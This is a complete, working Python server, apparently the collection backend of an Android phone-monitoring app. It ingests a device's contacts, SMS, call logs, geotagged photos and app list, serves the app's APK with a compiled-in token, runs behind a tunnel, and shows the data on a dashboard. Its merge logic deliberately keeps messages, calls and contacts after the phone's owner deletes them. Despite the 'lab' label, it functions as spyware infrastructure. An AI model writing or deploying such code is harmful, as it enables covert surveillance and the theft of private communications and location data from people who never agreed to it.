#!/usr/bin/env python3
"""
LAB PANEL — the receiver. Run it on a machine you own; only your own devices talk to it.

  python3 panel.py                          # localhost, random token printed
  python3 panel.py --token longsecret       # fixed token (what you use with a tunnel)
  python3 panel.py --host 0.0.0.0 --token … # only behind a tunnel you control

MULTI-DEVICE
------------
Every upload carries X-Device-Id / X-Device-Label, so a phone, an emulator and a
VM each get their own slot instead of overwriting one shared bucket. Devices are
kept in lab_data.json **forever** — there is no expiry and no idle pruning. The
only way a device leaves the panel is the "Forget" button (or --forget on the CLI),
and it re-registers itself on its next sync.

Device endpoints (POST, need the token + X-Device-Id):
  /api/contacts  /api/sms  /api/calllog  /api/photos  /api/device  /api/apps

Browser endpoints (GET, need the token):
  /                 dashboard (served from static/index.html)
  /api/devices      every device ever seen: label, first/last seen, counts, ip
  /api/summary     ?device=  counts + device card for one device
  /api/<bucket>     ?device=&offset=&limit=&q=
  /api/forget       POST {"id": "…"}  — the only way to remove a device
  /photo/<id>       stored thumbnail (content-addressed, cached forever)
  /api/access       last 100 requests with client IP
  /api/rev          {"rev": N} — tiny, for cheap polling
  /healthz          no token — for tunnel / uptime checks
  /app.apk          the APK to install (needs the password, like everything else)

SECURITY: token on every request; 250 ms brake on bad tokens. Put it on loopback,
or behind Cloudflare Tunnel with a long token.
"""
import argparse
import base64
import hashlib
import json
import os
import secrets
import threading
import time
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

MAX_BODY = 16 * 1024 * 1024
PHOTO_DIR = "lab_photos"
DATA_FILE = "lab_data.json"
STATIC = os.path.join(os.path.dirname(os.path.abspath(__file__)), "static", "index.html")
BASE = os.path.dirname(os.path.abspath(__file__))
APK_NAMES = ("static/app.apk", "app-debug.apk", "app.apk")


def apk_path():
    """The APK this panel hands out, or None.

    Serving it here means the phone never has to deal with a GitHub artifact ZIP —
    the one thing Android refuses with "There was a problem while parsing the
    package". It also keeps the APK behind the password: the binary contains the
    baked-in token, so it should not be a public link."""
    env = os.environ.get("LAB_APK")
    if env and os.path.isfile(env):
        return env
    for name in APK_NAMES:
        f = os.path.join(BASE, name)
        if os.path.isfile(f):
            return f
    return None

LISTS = ("contacts", "sms", "calllog", "photos", "apps")
SCALARS = ("device",)
BUCKETS = LISTS + SCALARS

LOCK = threading.Lock()
ACCESS = deque(maxlen=100)

STORE = {"rev": 0, "devices": {}}
TOKEN = ""
DASH = ""


# ------------------------------------------------------------------- devices
def now_iso():
    return time.strftime("%Y-%m-%d %H:%M:%S")


def new_device(dev_id, label):
    ts = time.time()
    return {
        "id": dev_id,
        "label": label or "Android device",
        "first_seen": now_iso(),
        "first_seen_ts": ts,
        "last_seen": None,
        "last_seen_ts": 0,
        "ip": "",
        "rev": 0,
        "counts": {k: 0 for k in LISTS},
        "data": dict({k: [] for k in LISTS}, device={}),
    }


def get_device(dev_id, label=""):
    d = STORE["devices"].get(dev_id)
    if d is None:
        d = new_device(dev_id, label)
        STORE["devices"][dev_id] = d
        print(f"[+] new device registered: {dev_id} ({d['label']})", flush=True)
    elif label and d.get("label") != label:
        d["label"] = label
    for k in LISTS:
        d.setdefault("data", {}).setdefault(k, [])
        d.setdefault("counts", {}).setdefault(k, 0)
    d["data"].setdefault("device", {})
    return d


def device_public(d):
    return {k: d.get(k) for k in
            ("id", "label", "first_seen", "first_seen_ts", "last_seen",
             "last_seen_ts", "ip", "rev", "counts")}


def pick_device(qs):
    """?device=<id>, else the most recently active one."""
    want = (qs.get("device", [""])[0] or "").strip()
    if want and want in STORE["devices"]:
        return STORE["devices"][want]
    best = None
    for d in STORE["devices"].values():
        if best is None or (d.get("last_seen_ts") or 0) > (best.get("last_seen_ts") or 0):
            best = d
    return best


# ------------------------------------------------------------------ login page
LOGIN_FAILS = {}                 # ip -> (fails, window_start)
LOGIN_WINDOW = 300               # 5 minutes
LOGIN_MAX = 5                    # attempts before a cool-down


def login_page(err=""):
    e = '<div class="err">' + err + '</div>' if err else ''
    return """<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>lab panel</title>
<style>
:root{--bg:#0b0e14;--card:#151a24;--line:#232a38;--fg:#e6edf3;--dim:#8b949e;--acc:#2563eb}
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:grid;place-items:center;background:var(--bg);
 color:var(--fg);font:14px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
form{background:var(--card);border:1px solid var(--line);border-radius:14px;padding:28px;
 width:min(360px,90vw)}
h1{margin:0 0 6px;font-size:16px;letter-spacing:.2px}
p{margin:0 0 18px;color:var(--dim);font-size:12px}
input{width:100%;padding:11px 12px;border-radius:9px;border:1px solid var(--line);
 background:#0e131b;color:var(--fg);font:inherit}
input:focus{outline:none;border-color:var(--acc)}
button{margin-top:12px;width:100%;padding:11px;border:0;border-radius:9px;background:var(--acc);
 color:#fff;font:inherit;font-weight:600;cursor:pointer}
button:hover{filter:brightness(1.1)}
.err{margin-top:12px;color:#f87171;font-size:12px}
</style>
<form method=post action=/login>
  <h1>Lab panel</h1>
  <p>Password required. The phone needs no password &mdash; it is compiled in.</p>
  <input name=password type=password autofocus autocomplete=current-password placeholder=password>
  <button>Unlock</button>
  """ + e + """
</form>
"""


# ------------------------------------------------------------------ storage
def photo_id(raw):
    return hashlib.sha1(raw).hexdigest()[:16]


MERGE_KEYS = {
    "sms":      lambda r: (r.get("address"), str(r.get("date")),
                           (r.get("body") or "")[:120]),
    "calllog":  lambda r: (r.get("number"), str(r.get("date")), str(r.get("duration"))),
    "contacts": lambda r: ((r.get("name") or "").strip().lower(),
                           (r.get("phone") or "").strip()),
}
MAX_BUCKET_ITEMS = 20000


def merge_rows(name, existing, incoming):
    """Union by a stable key, current snapshot first.

    The phone sends the *current* state of the phone. If someone deletes an SMS,
    a call log entry or a contact afterwards, that row simply disappears from the
    next payload — and without this merge the panel would forget it too. Keeping
    it means "what the app ever saw, the panel still has"."""
    key = MERGE_KEYS[name]
    out, seen = [], set()
    for r in list(incoming) + list(existing):
        if not isinstance(r, dict):
            continue
        try:
            k = key(r)
        except Exception:
            k = None
        if k is not None:
            if k in seen:
                continue
            seen.add(k)
        out.append(r)
    return out[:MAX_BUCKET_ITEMS]


def save_photos(items):
    os.makedirs(PHOTO_DIR, exist_ok=True)
    out = []
    for p in items if isinstance(items, list) else []:
        if not isinstance(p, dict):
            continue
        thumb = p.get("thumb") or ""
        if not thumb:
            continue
        try:
            raw = base64.b64decode(thumb)
        except Exception:
            continue
        if not raw:
            continue
        pid = photo_id(raw)
        path = os.path.join(PHOTO_DIR, pid + ".jpg")
        if not os.path.exists(path):
            try:
                with open(path, "wb") as f:
                    f.write(raw)
            except Exception:
                continue
        out.append({
            "id": pid, "name": p.get("name", ""), "bytes": p.get("bytes", 0),
            "taken": p.get("taken", 0), "added": p.get("added", 0),
            "w": p.get("w", 0), "h": p.get("h", 0),
            "lat": p.get("lat", 0), "lon": p.get("lon", 0), "path": p.get("path", ""),
        })
    return out


def persist():
    try:
        tmp = DATA_FILE + ".tmp"
        with open(tmp, "w") as f:
            json.dump(STORE, f, indent=1)
        os.replace(tmp, DATA_FILE)
    except Exception:
        pass


def load():
    """Restore devices from disk. Also migrates the old single-device file."""
    global STORE
    if not os.path.isfile(DATA_FILE):
        return
    try:
        with open(DATA_FILE) as f:
            raw = json.load(f)
    except Exception as e:
        print(f"[!] could not read {DATA_FILE}: {e}", flush=True)
        return

    if isinstance(raw, dict) and "devices" in raw:
        STORE = {"rev": int(raw.get("rev", 0)), "devices": raw.get("devices") or {}}
        for dev_id, d in list(STORE["devices"].items()):
            d.setdefault("id", dev_id)
            d.setdefault("counts", {k: 0 for k in LISTS})
            d.setdefault("data", dict({k: [] for k in LISTS}, device={}))
            for k in LISTS:
                d["data"].setdefault(k, [])
            d["data"].setdefault("device", {})
        print(f"[i] restored {len(STORE['devices'])} device(s) from {DATA_FILE}", flush=True)
        return

    # legacy: one flat {"contacts": [], "sms": [], ...} file
    if isinstance(raw, dict) and any(k in raw for k in LISTS + SCALARS):
        dev = new_device("legacy", "Legacy data (pre multi-device)")
        for k in LISTS:
            dev["data"][k] = raw.get(k) or []
            dev["counts"][k] = len(dev["data"][k]) if isinstance(dev["data"][k], list) else 0
        dev["data"]["device"] = raw.get("device") or {}
        dev["last_seen"] = raw.get("last_seen")
        dev["last_seen_ts"] = time.time() if raw.get("last_seen") else 0
        STORE["devices"]["legacy"] = dev
        persist()
        print("[i] migrated the old single-device lab_data.json into device 'legacy'",
              flush=True)


# ---------------------------------------------------------------- filtering
def match(row, q):
    if not q:
        return True
    q = q.lower()
    return any(q in str(v).lower() for v in row.values()) if isinstance(row, dict) else q in str(row).lower()


def page_rows(rows, qs):
    q = (qs.get("q", [""])[0] or "").strip()
    try:
        offset = max(0, int(qs.get("offset", ["0"])[0]))
    except ValueError:
        offset = 0
    try:
        limit = min(1000, max(1, int(qs.get("limit", ["100"])[0])))
    except ValueError:
        limit = 100
    hits = [r for r in rows if match(r, q)]
    return {"total": len(rows), "matched": len(hits), "offset": offset,
            "limit": limit, "rows": hits[offset:offset + limit]}


class H(BaseHTTPRequestHandler):
    server_version = "LabPanel"
    sys_version = ""                       # don't advertise the Python version
    protocol_version = "HTTP/1.1"

    def version_string(self):
        return self.server_version

    # ------------------------------------------------------------- plumbing
    def _send(self, code, body, ctype="application/json", extra=None):
        b = body.encode() if isinstance(body, str) else body
        extra = extra or {}
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        if "Cache-Control" not in extra:
            self.send_header("Cache-Control", "no-store")
        for k, v in extra.items():
            self.send_header(k, v)
        self.end_headers()
        if self.command == "HEAD":
            return
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def _json(self, obj, code=200, extra=None):
        self._send(code, json.dumps(obj), "application/json", extra)

    def _client_ip(self):
        for h in ("CF-Connecting-IP", "X-Forwarded-For"):
            v = self.headers.get(h)
            if v:
                return v.split(",")[0].strip()
        return self.client_address[0]

    def _is_https(self):
        proto = (self.headers.get("X-Forwarded-Proto") or "").split(",")[0].strip()
        return proto.lower() == "https"

    def _log_access(self, status):
        ACCESS.appendleft({
            "t": time.strftime("%H:%M:%S"),
            "ip": self._client_ip(),
            "path": self.path[:80],
            "status": status,
        })

    def _authed(self):
        if not TOKEN:            # --open / --demo: no gate at all (demo only)
            return True
        if secrets.compare_digest(self.headers.get("X-Lab-Token") or "", TOKEN):
            ok = True
        else:
            qs = parse_qs(urlparse(self.path).query)
            ok = qs.get("t", [""])[0] == TOKEN
            if not ok:
                for part in (self.headers.get("Cookie") or "").split(";"):
                    k, _, v = part.strip().partition("=")
                    if k == "labtok" and secrets.compare_digest(v, TOKEN):
                        ok = True
                        break
        if not ok:
            time.sleep(0.25)
            self._log_access(401)
        return ok

    # ------------------------------------------------------------------ GET
    def do_GET(self):
        u = urlparse(self.path)
        p, qs = u.path, parse_qs(u.query)

        if p == "/healthz":
            return self._json({"ok": True, "service": "lab-panel",
                               "apk": apk_path() is not None})
        if p == "/favicon.ico":
            return self._send(204, b"", "image/x-icon")

        # --- password login page (browser only; the app keeps using its header) ---
        if p == "/login":
            if not TOKEN:
                return self._send(302, "", "text/plain", {"Location": "/"})
            return self._send(200, login_page("Wrong password." if qs.get("e") else ""),
                              "text/html; charset=utf-8")
        if p == "/logout":
            return self._send(302, "", "text/plain", {
                "Location": "/login",
                "Set-Cookie": "labtok=; Path=/; Max-Age=0",
            })

        if not self._authed():
            # a browser asking for a page gets the form, an API call gets JSON
            if p in ("/", "/index.html", "/app.apk") or p.startswith("/photo/"):
                return self._send(302, "", "text/plain", {"Location": "/login"})
            return self._json({"ok": False, "error": "bad or missing token"}, 401)

        cookie = ({} if not TOKEN else
                  {"Set-Cookie": f"labtok={TOKEN}; Path=/; HttpOnly; SameSite=Strict"})

        if p == "/":
            return self._send(200, DASH, "text/html; charset=utf-8", cookie)

        if p == "/app.apk":
            f = apk_path()
            if not f:
                return self._json({"ok": False, "error": "no apk here",
                                   "hint": "copy app-debug.apk next to panel.py "
                                           "(tools/publish-apk.sh --here)"}, 404)
            try:
                with open(f, "rb") as fh:
                    data = fh.read()
            except Exception as e:
                return self._json({"ok": False, "error": str(e)}, 500)
            return self._send(200, data, "application/vnd.android.package-archive", {
                "Content-Disposition": 'attachment; filename="app-debug.apk"',
                "X-Content-Type-Options": "nosniff",
            })

        if p == "/api/rev":
            with LOCK:
                last = max((d.get("last_seen_ts") or 0 for d in STORE["devices"].values()),
                           default=0)
                return self._json({"rev": STORE["rev"],
                                   "last_seen_ts": last,
                                   "devices": len(STORE["devices"])})

        if p == "/api/devices":
            with LOCK:
                rows = sorted(STORE["devices"].values(),
                              key=lambda d: -(d.get("last_seen_ts") or 0))
                return self._json({"rows": [device_public(d) for d in rows]})

        if p == "/api/access":
            return self._json({"rows": list(ACCESS)})

        if p.startswith("/photo/"):
            pid = p.rsplit("/", 1)[-1]
            if not pid.isalnum():
                return self._json({"ok": False, "error": "bad id"}, 400)
            fn = os.path.join(PHOTO_DIR, pid + ".jpg")
            if not os.path.isfile(fn):
                return self._json({"ok": False, "error": "not found"}, 404)
            try:
                with open(fn, "rb") as f:
                    raw = f.read()
            except Exception:
                return self._json({"ok": False, "error": "read error"}, 500)
            return self._send(200, raw, "image/jpeg", {
                "Cache-Control": "public, max-age=31536000, immutable",
            })

        with LOCK:
            dev = pick_device(qs)
            if dev is None:
                if p == "/api/summary":
                    return self._json({"counts": {}, "device": {}, "last_seen": None,
                                       "devices": 0})
                if p.replace("/api/", "", 1) in BUCKETS:
                    return self._json({"total": 0, "matched": 0, "offset": 0,
                                       "limit": 100, "rows": []})
                return self._json({"ok": False, "error": "no devices yet"}, 404)

            if p == "/api/summary":
                return self._json({
                    "counts": dev.get("counts", {}),
                    "last_seen": dev.get("last_seen"),
                    "device": dev["data"].get("device", {}),
                    "devices": len(STORE["devices"]),
                    "id": dev["id"], "label": dev.get("label"),
                })

            bucket = p.replace("/api/", "", 1)
            if bucket in SCALARS:
                return self._json(dev["data"].get(bucket) or {})
            if bucket in LISTS:
                return self._json(page_rows(list(dev["data"].get(bucket) or []), qs))

        return self._json({"ok": False, "error": "not found"}, 404)

    def _login(self):
        ip = self._client_ip()
        now = time.time()
        fails, start = LOGIN_FAILS.get(ip, (0, now))
        if now - start > LOGIN_WINDOW:
            fails, start = 0, now
        if fails >= LOGIN_MAX:
            self._log_access(429)
            return self._send(429, login_page("Too many attempts. Wait 5 minutes."),
                              "text/html; charset=utf-8", {"Retry-After": "300"})

        try:
            n = int(self.headers.get("Content-Length", 0))
        except ValueError:
            n = 0
        raw = self.rfile.read(min(max(n, 0), 4096)).decode("utf-8", "replace")
        given = (parse_qs(raw).get("password") or [""])[0]

        if TOKEN and secrets.compare_digest(given, TOKEN):
            LOGIN_FAILS.pop(ip, None)
            self._log_access(200)
            secure = "; Secure" if self._is_https() else ""
            return self._send(302, "", "text/plain", {
                "Location": "/",
                "Set-Cookie": ("labtok=" + TOKEN +
                               "; Path=/; HttpOnly; SameSite=Strict; Max-Age=2592000" + secure),
            })

        LOGIN_FAILS[ip] = (fails + 1, start)
        time.sleep(0.8)                     # slow a guessing loop to a crawl
        self._log_access(401)
        return self._send(302, "", "text/plain", {"Location": "/login?e=1"})

    def do_HEAD(self):
        self.do_GET()

    # ----------------------------------------------------------------- POST
    def do_POST(self):
        if urlparse(self.path).path == "/login":
            return self._login()
        if not self._authed():
            return self._json({"ok": False, "error": "bad or missing token"}, 401)

        path = urlparse(self.path).path

        try:
            n = int(self.headers.get("Content-Length", 0))
        except ValueError:
            return self._json({"ok": False}, 400)
        if n <= 0:
            return self._json({"ok": False, "error": "empty body"}, 400)
        if n > MAX_BODY:
            self.close_connection = True
            return self._json({"ok": False, "error": "body too large"}, 413)

        try:
            payload = json.loads(self.rfile.read(n))
        except Exception as e:
            return self._json({"ok": False, "error": str(e)[:80]}, 400)

        # --- forget a device (the only delete path in the panel) ---
        if path == "/api/forget":
            dev_id = (payload or {}).get("id") if isinstance(payload, dict) else None
            if not dev_id:
                return self._json({"ok": False, "error": "id required"}, 400)
            with LOCK:
                gone = STORE["devices"].pop(dev_id, None)
                STORE["rev"] += 1
                persist()
                left = len(STORE["devices"])
            self._log_access(200)
            print(f"[-] forgot device {dev_id} ({'was known' if gone else 'not found'}), "
                  f"{left} left", flush=True)
            return self._json({"ok": gone is not None, "devices": left})

        name = path.replace("/api/", "", 1)
        if name not in BUCKETS:
            return self._json({"ok": False, "error": "unknown endpoint"}, 404)

        dev_id = (self.headers.get("X-Device-Id") or "").strip()[:64] or "unknown"
        label = (self.headers.get("X-Device-Label") or "").strip()[:64]

        if name in SCALARS:
            if not isinstance(payload, dict):
                return self._json({"ok": False, "error": "expected object"}, 400)
        else:
            if not isinstance(payload, list):
                return self._json({"ok": False, "error": "expected list"}, 400)
            if name == "photos":
                payload = save_photos(payload)

        with LOCK:
            dev = get_device(dev_id, label)
            if name in MERGE_KEYS:
                # reassign payload: the shared line below stores it, so assigning
                # dev["data"][name] here would just be overwritten again
                payload = merge_rows(name, dev["data"].get(name) or [], payload)
            if name == "photos":
                # Photos arrive incrementally (the phone sends what is new since its
                # cursor), so replacing the bucket threw away every earlier batch.
                # Union by content hash instead, newest first.
                merged = {p["id"]: p for p in (dev["data"].get("photos") or [])
                          if isinstance(p, dict) and p.get("id")}
                for p in payload:
                    merged[p["id"]] = p
                payload = sorted(merged.values(),
                                 key=lambda p: (p.get("added") or 0), reverse=True)
            dev["data"][name] = payload
            dev["counts"][name] = len(payload) if isinstance(payload, list) else 1
            dev["last_seen"] = now_iso()
            dev["last_seen_ts"] = time.time()
            dev["ip"] = self._client_ip()
            dev["rev"] = dev.get("rev", 0) + 1
            STORE["rev"] += 1
            persist()
            count, rev = dev["counts"][name], STORE["rev"]

        self._log_access(200)
        print(f"[+] {time.strftime('%H:%M:%S')}  {dev['label'][:22]:22s} {name:9s} "
              f"{count:5d} rec {n / 1024:7.0f} KB   rev={rev}", flush=True)
        return self._json({"ok": True, "device": dev_id, "stored": count, "rev": rev})

    def log_message(self, *a):
        pass


# -------------------------------------------------------------------- main
def main():
    global TOKEN, DASH
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1",
                    help="bind address (127.0.0.1 locally; 0.0.0.0 only behind a tunnel)")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--password", "--token", dest="token", default=None,
                    help="password for the browser and the phone (same value)")
    ap.add_argument("--open", "--demo", "--no-token", dest="open_panel",
                    action="store_true",
                    help="DEMO ONLY: no token. Anyone who has the URL can read the "
                         "dashboard, SMS, contacts, call log and photos.")
    ap.add_argument("--forget", metavar="DEVICE_ID",
                    help="remove a device from lab_data.json and exit")
    a = ap.parse_args()

    os.makedirs(PHOTO_DIR, exist_ok=True)

    with open(STATIC, "r", encoding="utf-8") as f:
        DASH = f.read()

    if a.forget:
        load()
        got = STORE["devices"].pop(a.forget, None)
        persist()
        print(("removed " if got else "no such device: ") + a.forget)
        print(f"{len(STORE['devices'])} device(s) remain: "
              + ", ".join(STORE["devices"].keys()))
        return

    # a systemd unit passes the password through the environment so it never shows
    # up in `ps aux` / shell history
    TOKEN = ("" if a.open_panel else
             (a.token or os.environ.get("LAB_PANEL_PASSWORD") or
              secrets.token_urlsafe(12)))
    load()

    print("┌─ LAB PANEL ─────────────────────────────────────────────")
    print(f"│  local      http://{a.host}:{a.port}")
    print("│  password   " + (TOKEN or "NONE (--open)"))
    print(f"│  devices    {len(STORE['devices'])} known, kept forever")
    print("│  log in at <url>/login with that password; the phone has it built in")
    if a.host == "0.0.0.0":
        print("│  WARNING    bound to all interfaces: anything that can route")
        print("│             here can reach the API. Token is the only gate.")
    print("└─────────────────────────────────────────────────────────")
    if not TOKEN:
        print()
        print("  !!  DEMO MODE — NO TOKEN  !!")
        print("  Anyone who has the URL can open the dashboard and read every")
        print("  device's SMS, contacts, call log and photos. Use --open only on")
        print("  a URL you are happy to hand out, and Ctrl-C when the demo ends.")
        print()
    print("Ctrl-C to stop", flush=True)

    ThreadingHTTPServer(("" if a.host == "0.0.0.0" else a.host, a.port), H).serve_forever()


if __name__ == "__main__":
    main()
